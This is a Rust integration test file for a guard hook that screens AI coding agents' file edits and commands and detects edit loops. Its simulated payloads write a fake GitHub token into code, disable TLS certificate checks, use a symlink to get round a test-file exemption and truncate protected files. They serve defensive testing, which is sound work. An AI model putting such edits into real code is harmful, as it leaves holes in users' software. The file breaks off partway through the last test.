#![allow(
    clippy::expect_used,
    clippy::unwrap_used,
    clippy::too_many_lines,
    reason = "Parity integration tests for adapters/antigravity/test_guard.py"
)]

use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::thread;

use serde_json::{Value, json};
use tempfile::TempDir;

fn bin() -> &'static str {
    env!("CARGO_BIN_EXE_myelum")
}

fn non_temp_dir() -> TempDir {
    let dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .expect("crates")
        .parent()
        .expect("workspace root")
        .join("target/test-tmp-hooks");
    fs::create_dir_all(&dir).expect("create test-tmp-hooks");
    tempfile::tempdir_in(&dir).expect("tempdir")
}

fn run_ag(
    home: &Path,
    cwd: &Path,
    event: &str,
    payload: &Value,
    extra_env: &[(&str, &str)],
) -> Output {
    let mut cmd = Command::new(bin());
    cmd.current_dir(cwd)
        .env("HOME", home)
        .env("ENGRAM_DATA_DIR", home.join("engram-data"))
        .env("XDG_STATE_HOME", home.join("state"))
        .env("XDG_CACHE_HOME", home.join("cache"))
        .env("ENGRAM_PLUGIN_DATA", home.join("plugin-data"))
        .env("DECIDE_OFFLINE", "1")
        .env_remove("MYELUM_GUARD")
        .env_remove("ENGRAM_GUARD")
        .env_remove("MYELUM_GUARD_MODE")
        .env_remove("MYELUM_GUARD_ON_ERROR")
        .arg("--offline")
        .args(["hook", "antigravity", event])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    for (k, v) in extra_env {
        cmd.env(k, v);
    }
    let mut child = cmd.spawn().expect("spawn ag hook");
    child
        .stdin
        .take()
        .expect("stdin")
        .write_all(payload.to_string().as_bytes())
        .expect("write");
    child.wait_with_output().expect("wait")
}

fn parse_decision(out: &Output) -> Option<(String, String)> {
    assert!(out.status.success());
    let s = String::from_utf8_lossy(&out.stdout);
    let t = s.trim();
    if t.is_empty() {
        return None;
    }
    let v: Value = serde_json::from_str(t).expect("valid JSON");
    Some((
        v["decision"].as_str().unwrap_or("").to_owned(),
        v["reason"].as_str().unwrap_or("").to_owned(),
    ))
}

#[test]
fn edit_tools_write_to_file_write_edit_replace_multi_replace_and_modes() {
    let td = TempDir::new().expect("tempdir outside myelum repo");
    let home = td.path().join("home");
    let ws = td.path().join("ws");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(ws.join("src")).unwrap();

    let secret_key = concat!("ghp_", "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8");

    // 1. write_to_file using CodeContent + TargetFile (universal security rule -> deny in auto mode!)
    let wtf_path = ws.join("src/cfg.py");
    let wtf_payload = json!({
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_to_file",
            "args": {
                "TargetFile": wtf_path.to_str().unwrap(),
                "CodeContent": format!("API_KEY = \"{secret_key}\"\n")
            }
        }
    });
    let (dec, reason) = parse_decision(&run_ag(&home, &ws, "pre-tool-use", &wtf_payload, &[]))
        .expect("write_to_file secret must trigger");
    assert_eq!(dec, "deny");
    assert!(reason.contains("hardcoded_secret"));

    // MYELUM_GUARD_MODE=ask overrides auto to ask; warn passes through with stderr diag
    let (dec_ask, _) = parse_decision(&run_ag(
        &home,
        &ws,
        "pre-tool-use",
        &wtf_payload,
        &[("MYELUM_GUARD_MODE", "ask")],
    ))
    .expect("ask mode");
    assert_eq!(dec_ask, "ask");

    let warn_out = run_ag(
        &home,
        &ws,
        "pre-tool-use",
        &wtf_payload,
        &[("MYELUM_GUARD_MODE", "warn")],
    );
    assert!(parse_decision(&warn_out).is_none());
    assert!(String::from_utf8_lossy(&warn_out.stderr).contains("hardcoded_secret"));

    // MYELUM_GUARD=off / ENGRAM_GUARD=off disables screening
    for var in ["MYELUM_GUARD", "ENGRAM_GUARD"] {
        assert!(
            parse_decision(&run_ag(
                &home,
                &ws,
                "pre-tool-use",
                &wtf_payload,
                &[(var, "off")]
            ))
            .is_none()
        );
    }

    // 2. write_file using Content + Path (clean file allows; GHA unpinned catches; pinned allows)
    let gha_path = ws.join(".github/workflows/ci.yml");
    let gha_bad = json!({
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_file",
            "args": {
                "Path": gha_path.to_str().unwrap(),
                "Content": "jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n"
            }
        }
    });
    let (dec, reason) = parse_decision(&run_ag(&home, &ws, "pre-tool-use", &gha_bad, &[]))
        .expect("unpinned GHA must catch");
    assert_eq!(dec, "deny");
    assert!(reason.contains("gha_unpinned_action"));

    let gha_good = json!({
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_file",
            "args": {
                "Path": gha_path.to_str().unwrap(),
                "Content": "jobs:\n  build:\n    steps:\n      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9b6839\n"
            }
        }
    });
    assert!(parse_decision(&run_ag(&home, &ws, "pre-tool-use", &gha_good, &[])).is_none());

    // 3. edit_file single Target/Replacement and Edits array
    let rs_client = ws.join("src/client.rs");
    fs::write(
        &rs_client,
        "fn make_client(b: Builder) -> Builder {\n    b.danger_accept_invalid_certs(false)\n}\n",
    )
    .unwrap();
    let edit_single = json!({
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "edit_file",
            "args": {
                "Path": rs_client.to_str().unwrap(),
                "Target": "danger_accept_invalid_certs(false)",
                "Replacement": "danger_accept_invalid_certs(true)"
            }
        }
    });
    let (_, reason) = parse_decision(&run_ag(&home, &ws, "pre-tool-use", &edit_single, &[]))
        .expect("tls_verify_disabled");
    assert!(reason.contains("tls_verify_disabled"));

    let edit_multi = json!({
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "edit_file",
            "args": {
                "Path": rs_client.to_str().unwrap(),
                "Edits": [
                    { "Target": "danger_accept_invalid_certs(false)", "Replacement": "danger_accept_invalid_certs(true)" }
                ]
            }
        }
    });
    assert!(parse_decision(&run_ag(&home, &ws, "pre-tool-use", &edit_multi, &[])).is_some());

    // 4. replace_file_content & multi_replace_file_content
    let rfc = json!({
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "replace_file_content",
            "args": {
                "TargetFile": rs_client.to_str().unwrap(),
                "StartLine": 2,
                "TargetContent": "    b.danger_accept_invalid_certs(false)",
                "ReplacementContent": "    b.danger_accept_invalid_certs(true)"
            }
        }
    });
    assert!(parse_decision(&run_ag(&home, &ws, "pre-tool-use", &rfc, &[])).is_some());

    let mrfc = json!({
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "multi_replace_file_content",
            "args": {
                "TargetFile": rs_client.to_str().unwrap(),
                "ReplacementChunks": [
                    {
                        "StartLine": 2,
                        "TargetContent": "    b.danger_accept_invalid_certs(false)",
                        "ReplacementContent": "    b.danger_accept_invalid_certs(true)"
                    }
                ]
            }
        }
    });
    assert!(parse_decision(&run_ag(&home, &ws, "pre-tool-use", &mrfc, &[])).is_some());
}

#[test]
fn rust_cfg_test_visibility_strict_sentinels_symlink_escape_and_large_utf8_line() {
    let td = non_temp_dir();
    let home = td.path().join("home");
    let ws = td.path().join("strict-repo");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(ws.join("src")).unwrap();
    fs::create_dir_all(ws.join("tests")).unwrap();
    // Auto-detect strict via Cargo.toml `[package] name = "engram"`
    fs::write(ws.join("Cargo.toml"), "[package]\nname = \"engram\"\n").unwrap();

    let rs_file = ws.join("src/lib.rs");
    fs::write(
        &rs_file,
        "pub fn prod(v: Option<i32>) -> i32 {\n    v.unwrap_or(0)\n}\n\n\
         #[cfg(test)]\nmod tests {\n    #[test]\n    fn t() {\n        let x = Some(1);\n        let _ = x;\n    }\n}\n",
    )
    .unwrap();

    // Editing inside #[cfg(test)] to add `.unwrap()` MUST ALLOW (full Rust context preserved!)
    let test_edit = json!({
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "edit_file",
            "args": {
                "Path": rs_file.to_str().unwrap(),
                "Target": "        let _ = x;",
                "Replacement": "        assert_eq!(x.unwrap(), 1);"
            }
        }
    });
    assert!(
        parse_decision(&run_ag(&home, &ws, "pre-tool-use", &test_edit, &[])).is_none(),
        "#[cfg(test)] unwrap must be allowed"
    );

    // Editing prod function in SAME file to add `.unwrap()` MUST DENY in strict repo!
    let prod_edit = json!({
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "edit_file",
            "args": {
                "Path": rs_file.to_str().unwrap(),
                "Target": "    v.unwrap_or(0)",
                "Replacement": "    v.unwrap()"
            }
        }
    });
    let (dec, reason) = parse_decision(&run_ag(&home, &ws, "pre-tool-use", &prod_edit, &[]))
        .expect("prod unwrap in strict repo must deny");
    assert_eq!(dec, "deny");
    assert!(reason.contains("unwrap"), "reason={reason}");

    // Symlink escape: tests/sneaky.rs -> ../src/lib.rs MUST resolve real target `src/lib.rs` and DENY!
    #[cfg(unix)]
    {
        let sneaky = ws.join("tests/sneaky.rs");
        std::os::unix::fs::symlink(&rs_file, &sneaky).unwrap();
        let sneaky_edit = json!({
            "workspacePaths": [ws.to_str().unwrap()],
            "toolCall": {
                "name": "edit_file",
                "args": {
                    "Path": sneaky.to_str().unwrap(),
                    "Target": "    v.unwrap_or(0)",
                    "Replacement": "    v.unwrap()"
                }
            }
        });
        let (s_dec, _) = parse_decision(&run_ag(&home, &ws, "pre-tool-use", &sneaky_edit, &[]))
            .expect("symlink escape to prod src/lib.rs must deny");
        assert_eq!(s_dec, "deny");
    }

    // 1.6 MB single-line secret with multi-byte UTF-8 boundary MUST still catch secret without panicking
    let key = concat!("ghp_", "Z9y8X7w6V5u4T3s2R1q0P9o8N7m6L5k4J3i2");
    let pad = "ă".repeat(820_000); // > 1.6 MB UTF-8
    let huge_payload = json!({
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_file",
            "args": {
                "Path": ws.join("src/huge.py").to_str().unwrap(),
                "Content": format!("K = \"{key}\" # {pad}\n")
            }
        }
    });
    let (h_dec, h_reason) = parse_decision(&run_ag(&home, &ws, "pre-tool-use", &huge_payload, &[]))
        .expect("1.6MB single-line secret must still be caught");
    assert_eq!(h_dec, "deny");
    assert!(h_reason.contains("hardcoded_secret"));

    // Non-strict repo (under /tmp, no myelum-cli ancestor) with warning-only hit passes through
    let non_strict_td = TempDir::new().expect("non-strict tempdir");
    let non_strict = non_strict_td.path().join("plain-repo");
    fs::create_dir_all(non_strict.join("src")).unwrap();
    let warn_only = json!({
        "workspacePaths": [non_strict.to_str().unwrap()],
        "toolCall": {
            "name": "write_file",
            "args": {
                "Path": non_strict.join("src/main.rs").to_str().unwrap(),
                "Content": "pub fn f(v: Option<i32>) -> i32 { v.unwrap() }\n"
            }
        }
    });
    let wo_out = run_ag(&home, &non_strict, "pre-tool-use", &warn_only, &[]);
    assert!(parse_decision(&wo_out).is_none());
}

#[test]
fn guard_loop_exact_repeat_debounce_green_clear_permissions_symlink_and_parallel_flock() {
    let td = non_temp_dir();
    let home = td.path().join("home");
    let ws = td.path().join("ws");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(ws.join("src")).unwrap();

    let target = ws.join("src/app.py");
    fs::write(&target, "def f():\n    return 1\n").unwrap();

    let post_edit = |session: &str, rep: &str| {
        json!({
            "conversationId": session,
            "workspacePaths": [ws.to_str().unwrap()],
            "toolCall": {
                "name": "edit_file",
                "args": {
                    "Path": target.to_str().unwrap(),
                    "Target": "return 1",
                    "Replacement": rep
                }
            }
        })
    };
    let pre_inv = |session: &str| {
        json!({
            "conversationId": session,
            "invocationNum": 2,
            "workspacePaths": [ws.to_str().unwrap()]
        })
    };

    // 1. Two identical edits -> PreInvocation emits loop-check warning (no `metadata`!)
    let s1 = "conv-loop-repeat";
    let _ = run_ag(&home, &ws, "post-tool-use", &post_edit(s1, "return 2"), &[]);
    let _ = run_ag(&home, &ws, "post-tool-use", &post_edit(s1, "return 2"), &[]);

    let pi1 = run_ag(&home, &ws, "pre-invocation", &pre_inv(s1), &[]);
    let pi1_val: Value = serde_json::from_slice(&pi1.stdout).expect("pi1 json");
    let steps = pi1_val["injectSteps"].as_array().expect("injectSteps");
    assert!(!steps.is_empty());
    assert!(
        steps[0].get("metadata").is_none(),
        "AG must never emit metadata"
    );
    let msg = steps[0]["systemMessage"]["systemMessage"].as_str().unwrap();
    assert!(msg.contains("myelum guard loop-check warning"));
    assert!(msg.contains("exact_repeat"));

    // 2. Debounce: immediate second PreInvocation without new edit MUST NOT re-alert (`{}`)
    let pi2 = run_ag(&home, &ws, "pre-invocation", &pre_inv(s1), &[]);
    assert_eq!(String::from_utf8_lossy(&pi2.stdout).trim(), "{}");

    // 3. Verify 0700 dir and 0600 file permissions on guard-loop state
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let gdir = home.join("plugin-data/guard-loop");
        let dmode = fs::metadata(&gdir).unwrap().permissions().mode() & 0o777;
        assert_eq!(dmode, 0o700);
        let fmode = fs::metadata(gdir.join(format!("{s1}.json")))
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(fmode, 0o600);
    }

    // 4. Failing check command records ci_failures=1 + error_signature, green check clears it to 0
    let fail_check = json!({
        "conversationId": s1,
        "workspacePaths": [ws.to_str().unwrap()],
        "error": "FAILED tests/test_x.py::test_a - AssertionError",
        "toolCall": { "name": "run_command", "args": { "CommandLine": "pytest -q" } }
    });
    let _ = run_ag(&home, &ws, "post-tool-use", &fail_check, &[]);
    let state_path = home.join(format!("plugin-data/guard-loop/{s1}.json"));
    let st_fail: Value = serde_json::from_str(&fs::read_to_string(&state_path).unwrap()).unwrap();
    assert_eq!(
        st_fail["steps"].as_array().unwrap().last().unwrap()["ci_failures"],
        1
    );
    assert!(
        st_fail["steps"].as_array().unwrap().last().unwrap()["error_signature"]
            .as_str()
            .unwrap()
            .contains("AssertionError")
    );

    let pass_check = json!({
        "conversationId": s1,
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": { "name": "run_command", "args": { "CommandLine": "pytest -q" } }
    });
    let _ = run_ag(&home, &ws, "post-tool-use", &pass_check, &[]);
    let st_pass: Value = serde_json::from_str(&fs::read_to_string(&state_path).unwrap()).unwrap();
    assert_eq!(
        st_pass["steps"].as_array().unwrap().last().unwrap()["ci_failures"],
        0
    );
    assert_eq!(
        st_pass["steps"].as_array().unwrap().last().unwrap()["error_signature"],
        ""
    );

    // 5. Symlink refusal: replace state file with symlink -> hook refuses to write through symlink
    #[cfg(unix)]
    {
        let s_sym = "conv-loop-sym";
        let gdir = home.join("plugin-data/guard-loop");
        let victim = td.path().join("victim.txt");
        fs::write(&victim, "untouched").unwrap();
        std::os::unix::fs::symlink(&victim, gdir.join(format!("{s_sym}.json"))).unwrap();
        let _ = run_ag(
            &home,
            &ws,
            "post-tool-use",
            &post_edit(s_sym, "return 9"),
            &[],
        );
        assert_eq!(fs::read_to_string(&victim).unwrap(), "untouched");
    }

    // 6. Parallel flock contention: 6 concurrent post-tool-use edits record cleanly without corruption
    let s_par = "conv-loop-par";
    let handles: Vec<_> = (0..6)
        .map(|i| {
            let h = home.clone();
            let w = ws.clone();
            let p = post_edit(s_par, &format!("return {i}"));
            thread::spawn(move || {
                let out = run_ag(&h, &w, "post-tool-use", &p, &[]);
                assert!(out.status.success());
            })
        })
        .collect();
    for handle in handles {
        handle.join().expect("join thread");
    }
    let par_raw = fs::read_to_string(home.join(format!("plugin-data/guard-loop/{s_par}.json")))
        .expect("parallel state exists");
    let par_val: Value = serde_json::from_str(&par_raw).expect("valid JSON under flock");
    assert_eq!(par_val["total_steps"].as_u64(), Some(6));

    // 7. Flip-flop detection (A -> B -> A revert) triggers loop-check warning!
    let s_ff = "conv-loop-flipflop";
    let _ = run_ag(
        &home,
        &ws,
        "post-tool-use",
        &post_edit(s_ff, "return 42"),
        &[],
    );
    let revert_edit = json!({
        "conversationId": s_ff,
        "workspacePaths": [ws.to_str().unwrap()],
        "toolCall": {
            "name": "edit_file",
            "args": {
                "Path": target.to_str().unwrap(),
                "Target": "return 42",
                "Replacement": "return 1"
            }
        }
    });
    let _ = run_ag(&home, &ws, "post-tool-use", &revert_edit, &[]);
    let ff_out = run_ag(&home, &ws, "pre-invocation", &pre_inv(s_ff), &[]);
    let ff_val: Value = serde_json::from_slice(&ff_out.stdout).expect("ff json");
    let ff_msg = ff_val["injectSteps"][0]["systemMessage"]["systemMessage"]
        .as_str()
        .unwrap();
    assert!(ff_msg.contains("flip_flop"), "ff_msg={ff_msg}");
}

fn run_codex(
    home: &Path,
    cwd: &Path,
    event: &str,
    payload: &Value,
    extra_env: &[(&str, &str)],
) -> Output {
    let mut cmd = Command::new(bin());
    cmd.current_dir(cwd)
        .env("HOME", home)
        .env("ENGRAM_DATA_DIR", home.join("engram-data"))
        .env("XDG_STATE_HOME", home.join("state"))
        .env("XDG_CACHE_HOME", home.join("cache"))
        .env("ENGRAM_PLUGIN_DATA", home.join("plugin-data"))
        .env("DECIDE_OFFLINE", "1")
        .env_remove("MYELUM_GUARD")
        .env_remove("ENGRAM_GUARD")
        .env_remove("MYELUM_GUARD_MODE")
        .env_remove("MYELUM_GUARD_ON_ERROR")
        .arg("--offline")
        .args(["hook", "codex", event])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    for (k, v) in extra_env {
        cmd.env(k, v);
    }
    let mut child = cmd.spawn().expect("spawn codex hook");
    child
        .stdin
        .take()
        .expect("stdin")
        .write_all(payload.to_string().as_bytes())
        .expect("write");
    child.wait_with_output().expect("wait")
}

#[test]
fn malformed_pre_tool_envelopes_and_edit_calls_respect_error_policy_and_strict() {
    let td = TempDir::new().expect("tempdir outside myelum repo");
    let home = td.path().join("home");
    let open_ws = td.path().join("open-ws");
    let strict_ws = td.path().join("strict-ws");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(&open_ws).unwrap();
    fs::create_dir_all(strict_ws.join(".myelum")).unwrap();
    fs::write(strict_ws.join(".myelum/guard-strict"), "").unwrap();

    let target_open = open_ws.join("app.py");
    let target_strict = strict_ws.join("app.py");

    let malformed_ag_cases = |ws: &Path, target: &Path| -> Vec<(&'static str, Value)> {
        vec![
            (
                "missing toolCall",
                json!({"workspacePaths": [ws.to_str().unwrap()]}),
            ),
            (
                "missing toolCall.name",
                json!({"workspacePaths": [ws.to_str().unwrap()], "toolCall": {"args": {}}}),
            ),
            (
                "missing toolCall.args",
                json!({"workspacePaths": [ws.to_str().unwrap()], "toolCall": {"name": "write_to_file"}}),
            ),
            (
                "write_to_file missing TargetFile",
                json!({
                    "workspacePaths": [ws.to_str().unwrap()],
                    "toolCall": {"name": "write_to_file", "args": {"CodeContent": "x = 1\n"}}
                }),
            ),
            (
                "write_to_file missing CodeContent",
                json!({
                    "workspacePaths": [ws.to_str().unwrap()],
                    "toolCall": {"name": "write_to_file", "args": {"TargetFile": target.to_str().unwrap()}}
                }),
            ),
            (
                "edit_file missing Replacement",
                json!({
                    "workspacePaths": [ws.to_str().unwrap()],
                    "toolCall": {"name": "edit_file", "args": {"Path": target.to_str().unwrap(), "Target": "old"}}
                }),
            ),
            (
                "multi_replace empty chunks",
                json!({
                    "workspacePaths": [ws.to_str().unwrap()],
                    "toolCall": {"name": "multi_replace_file_content", "args": {"TargetFile": target.to_str().unwrap(), "ReplacementChunks": []}}
                }),
            ),
        ]
    };

    // 1. AG malformed payloads deny under MYELUM_GUARD_ON_ERROR=closed AND under guard-strict!
    for (label, payload) in malformed_ag_cases(&open_ws, &target_open) {
        let (dec, reason) = parse_decision(&run_ag(
            &home,
            &open_ws,
            "pre-tool-use",
            &payload,
            &[("MYELUM_GUARD_ON_ERROR", "closed")],
        ))
        .unwrap_or_else(|| panic!("closed mode must deny AG {label}"));
        assert_eq!(dec, "deny", "label={label}");
        assert!(
            reason.contains("malformed"),
            "label={label} reason={reason}"
        );

        let (warn_dec, _) = parse_decision(&run_ag(
            &home,
            &open_ws,
            "pre-tool-use",
            &payload,
            &[("MYELUM_GUARD_ON_ERROR", "warn")],
        ))
        .unwrap_or_else(|| panic!("warn mode must ask AG {label}"));
        assert_eq!(warn_dec, "ask", "label={label}");
    }
    for (label, payload) in malformed_ag_cases(&strict_ws, &target_strict) {
        let (dec, reason) =
            parse_decision(&run_ag(&home, &strict_ws, "pre-tool-use", &payload, &[]))
                .unwrap_or_else(|| panic!("guard-strict must deny AG {label}"));
        assert_eq!(dec, "deny", "label={label}");
        assert!(
            reason.contains("malformed"),
            "label={label} reason={reason}"
        );
    }

    // 2. Codex missing tool_name / missing tool_input deny under closed AND guard-strict!
    for (label, payload) in [
        (
            "missing tool_name",
            json!({"cwd": open_ws.to_str().unwrap(), "tool_input": {"command": "ls"}}),
        ),
        (
            "missing tool_input",
            json!({"cwd": open_ws.to_str().unwrap(), "tool_name": "Bash"}),
        ),
        (
            "non-object tool_input",
            json!({"cwd": open_ws.to_str().unwrap(), "tool_name": "Bash", "tool_input": "ls"}),
        ),
    ] {
        let out_closed = run_codex(
            &home,
            &open_ws,
            "pre-tool-use",
            &payload,
            &[("MYELUM_GUARD_ON_ERROR", "closed")],
        );
        let v: Value = serde_json::from_slice(&out_closed.stdout)
            .unwrap_or_else(|e| panic!("closed mode must deny Codex {label}: {e}"));
        assert_eq!(v["hookSpecificOutput"]["permissionDecision"], "deny");

        let mut strict_payload = payload.clone();
        strict_payload["cwd"] = json!(strict_ws.to_str().unwrap());
        let out_strict = run_codex(&home, &strict_ws, "pre-tool-use", &strict_payload, &[]);
        let vs: Value = serde_json::from_slice(&out_strict.stdout)
            .unwrap_or_else(|e| panic!("guard-strict must deny Codex {label}: {e}"));
        assert_eq!(vs["hookSpecificOutput"]["permissionDecision"], "deny");
    }

    // 3. Legitimate no-op identical-text edit and explicit EmptyFile write STILL ALLOW even under strict + closed!
    let noop_edit = json!({
        "workspacePaths": [strict_ws.to_str().unwrap()],
        "toolCall": {
            "name": "edit_file",
            "args": {
                "Path": target_strict.to_str().unwrap(),
                "Target": "x = 1",
                "Replacement": "x = 1"
            }
        }
    });
    assert!(
        parse_decision(&run_ag(
            &home,
            &strict_ws,
            "pre-tool-use",
            &noop_edit,
            &[("MYELUM_GUARD_ON_ERROR", "closed")],
        ))
        .is_none(),
        "legitimate identical-text no-op edit must allow"
    );

    let empty_write = json!({
        "workspacePaths": [strict_ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_to_file",
            "args": {
                "TargetFile": target_strict.to_str().unwrap(),
                "EmptyFile": true
            }
        }
    });
    assert!(
        parse_decision(&run_ag(
            &home,
            &strict_ws,
            "pre-tool-use",
            &empty_write,
            &[("MYELUM_GUARD_ON_ERROR", "closed")],
        ))
        .is_none(),
        "legitimate EmptyFile write on nonexistent file must allow"
    );
}

#[test]
fn file_overwrite_screens_removed_preimage_lines_and_handles_unreadable_or_oversized() {
    let td = TempDir::new().expect("tempdir outside myelum repo");
    let home = td.path().join("home");
    let strict_ws = td.path().join("strict-ws");
    let open_ws = td.path().join("open-ws");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(strict_ws.join(".myelum")).unwrap();
    fs::write(strict_ws.join(".myelum/guard-strict"), "").unwrap();
    fs::create_dir_all(strict_ws.join("src")).unwrap();
    fs::create_dir_all(open_ws.join("src")).unwrap();

    // 1. Brand-new nonexistent file with EmptyFile: true -> ALLOWED.
    let brand_new = strict_ws.join("src/brand_new.rs");
    let new_empty = json!({
        "workspacePaths": [strict_ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_to_file",
            "args": { "TargetFile": brand_new.to_str().unwrap(), "EmptyFile": true }
        }
    });
    assert!(
        parse_decision(&run_ag(
            &home,
            &strict_ws,
            "pre-tool-use",
            &new_empty,
            &[("MYELUM_GUARD_ON_ERROR", "closed")],
        ))
        .is_none(),
        "EmptyFile on nonexistent file must allow"
    );

    // 2. Existing Rust file with #![forbid(unsafe_code)] truncated via EmptyFile: true -> DENIED!
    let protected_rs = strict_ws.join("src/lib.rs");
    let protected_body = "#![forbid(unsafe_code)]\n\npub fn safe_value() -> i32 {\n    1\n}\n";
    fs::write(&protected_rs, protected_body).unwrap();

    let truncate_empty = json!({
        "workspacePaths": [strict_ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_to_file",
            "args": { "TargetFile": protected_rs.to_str().unwrap(), "EmptyFile": true }
        }
    });
    let (dec, reason) = parse_decision(&run_ag(
        &home,
        &strict_ws,
        "pre-tool-use",
        &truncate_empty,
        &[],
    ))
    .expect("EmptyFile overwrite removing #![forbid(unsafe_code)] must deny");
    assert_eq!(dec, "deny");
    assert!(reason.contains("forbid_unsafe"), "reason={reason}");

    // 3. Existing frozen migrations.rs truncated via write_file Content: "" -> DENIED even in open_ws!
    let mig_rs = open_ws.join("src/migrations.rs");
    fs::write(
        &mig_rs,
        "pub const MIGRATION_V1: &str = \"CREATE TABLE t (id INTEGER PRIMARY KEY);\";\n",
    )
    .unwrap();
    let truncate_mig = json!({
        "workspacePaths": [open_ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_file",
            "args": { "Path": mig_rs.to_str().unwrap(), "Content": "" }
        }
    });
    let (mdec, mreason) =
        parse_decision(&run_ag(&home, &open_ws, "pre-tool-use", &truncate_mig, &[]))
            .expect("empty overwrite of migrations.rs must deny");
    assert_eq!(mdec, "deny");
    assert!(
        mreason.contains("frozen_migration_edit"),
        "reason={mreason}"
    );

    // 4. Non-empty replacement removing #![forbid(unsafe_code)] via write_file & write_to_file -> DENIED!
    for (tool, path_k, body_k) in [
        ("write_file", "Path", "Content"),
        ("write_to_file", "TargetFile", "CodeContent"),
    ] {
        let replace_payload = json!({
            "workspacePaths": [strict_ws.to_str().unwrap()],
            "toolCall": {
                "name": tool,
                "args": {
                    path_k: protected_rs.to_str().unwrap(),
                    body_k: "pub fn safe_value() -> i32 {\n    2\n}\n"
                }
            }
        });
        let (rdec, rreason) = parse_decision(&run_ag(
            &home,
            &strict_ws,
            "pre-tool-use",
            &replace_payload,
            &[],
        ))
        .unwrap_or_else(|| panic!("{tool} removing #![forbid(unsafe_code)] must deny"));
        assert_eq!(rdec, "deny", "tool={tool}");
        assert!(
            rreason.contains("forbid_unsafe"),
            "tool={tool} reason={rreason}"
        );
    }

    // 5. Non-empty replacement KEEPING #![forbid(unsafe_code)] intact and changing a safe line -> ALLOWED!
    let keep_guard = json!({
        "workspacePaths": [strict_ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_file",
            "args": {
                "Path": protected_rs.to_str().unwrap(),
                "Content": "// doc\n#![forbid(unsafe_code)]\n\npub fn safe_value() -> i32 {\n    2\n}\n"
            }
        }
    });
    assert!(
        parse_decision(&run_ag(&home, &strict_ws, "pre-tool-use", &keep_guard, &[])).is_none(),
        "overwrite preserving #![forbid(unsafe_code)] must not false-positive"
    );

    // 6. Byte-for-byte identical overwrite -> true no-op ALLOWED!
    let same_write = json!({
        "workspacePaths": [strict_ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_file",
            "args": {
                "Path": protected_rs.to_str().unwrap(),
                "Content": protected_body
            }
        }
    });
    assert!(
        parse_decision(&run_ag(
            &home,
            &strict_ws,
            "pre-tool-use",
            &same_write,
            &[("MYELUM_GUARD_ON_ERROR", "closed")],
        ))
        .is_none(),
        "byte-for-byte identical overwrite must allow"
    );

    // 7. Existing unreadable (chmod 0000) file -> DENIED under closed & guard-strict!
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let unreadable_open = open_ws.join("src/unreadable.rs");
        fs::write(&unreadable_open, "#![forbid(unsafe_code)]\n").unwrap();
        fs::set_permissions(&unreadable_open, fs::Permissions::from_mode(0o000)).unwrap();

        let unreadable_strict = strict_ws.join("src/unreadable.rs");
        fs::write(&unreadable_strict, "#![forbid(unsafe_code)]\n").unwrap();
        fs::set_permissions(&unreadable_strict, fs::Permissions::from_mode(0o000)).unwrap();

        let p_open = json!({
            "workspacePaths": [open_ws.to_str().unwrap()],
            "toolCall": {
                "name": "write_to_file",
                "args": { "TargetFile": unreadable_open.to_str().unwrap(), "EmptyFile": true }
            }
        });
        let closed_res = parse_decision(&run_ag(
            &home,
            &open_ws,
            "pre-tool-use",
            &p_open,
            &[("MYELUM_GUARD_ON_ERROR", "closed")],
        ));

        let p_strict = json!({
            "workspacePaths": [strict_ws.to_str().unwrap()],
            "toolCall": {
                "name": "write_file",
                "args": { "Path": unreadable_strict.to_str().unwrap(), "Content": "fn ok() {}\n" }
            }
        });
        let strict_res = parse_decision(&run_ag(&home, &strict_ws, "pre-tool-use", &p_strict, &[]));

        // Restore permissions before asserting so TempDir always cleans up!
        let _ = fs::set_permissions(&unreadable_open, fs::Permissions::from_mode(0o600));
        let _ = fs::set_permissions(&unreadable_strict, fs::Permissions::from_mode(0o600));

        let (cdec, _) = closed_res.expect("unreadable preimage must deny under closed");
        assert_eq!(cdec, "deny");
        let (sdec, _) = strict_res.expect("unreadable preimage must deny under guard-strict");
        assert_eq!(sdec, "deny");
    }

    // 8. Existing oversized (> 2 MiB) file -> DENIED under closed & guard-strict!
    let huge = "a".repeat(2 * 1024 * 1024 + 64);
    let oversized_open = open_ws.join("src/huge.rs");
    let oversized_strict = strict_ws.join("src/huge.rs");
    fs::write(&oversized_open, &huge).unwrap();
    fs::write(&oversized_strict, &huge).unwrap();

    let p_huge_open = json!({
        "workspacePaths": [open_ws.to_str().unwrap()],
        "toolCall": {
            "name": "write_to_file",
            "args": { "TargetFile": oversized_open.to_str().unwrap(), "EmptyFile": true }
        }
    });
    let (hdec, _) = parse_decision(&run_ag(
        &home,
        &open_ws,
        "pre-tool-use",
        &p_huge_open,
